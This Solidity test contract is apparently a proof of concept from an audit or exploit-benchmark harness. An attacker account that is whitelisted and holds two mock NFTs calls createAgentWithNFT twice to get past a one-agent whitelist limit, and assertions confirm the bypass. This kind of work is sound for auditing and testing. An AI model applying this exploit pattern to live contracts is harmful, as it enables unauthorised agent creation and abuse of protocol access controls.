// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L11_r1 is ExhibitHarness {
    address internal attacker;
    MockERC721 internal nft;

    function exploit() internal override {
        _impact("token_decimals", 18);

        attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupWhitelistedNftOwner();

        bytes32 pid1 = keccak256("project-1");
        vm.prank(attacker);
        blueprint.createAgentWithNFT(pid1, "proposal-1", address(0), "https://server-1", 1);

        assertEq(uint256(uint8(blueprint.whitelistUsers(attacker))), 1, "whitelist status changed after first agent");

        bytes32 pid2 = keccak256("project-2");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid2,
            "proposal-2",
            address(0),
            "https://server-2",
            2
        );

        vm.prank(attacker);
        bool ok = _bypass("whitelistedUserCreatesSecondAgentViaNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(uint256(uint8(blueprint.whitelistUsers(attacker))), 1, "whitelist status consumed");
        assertEq(uint256(uint8(blueprint.nftTokenIdMap(2))), 2, "second NFT not consumed");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request");
    }

    function _setupWhitelistedNftOwner() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
    }
}
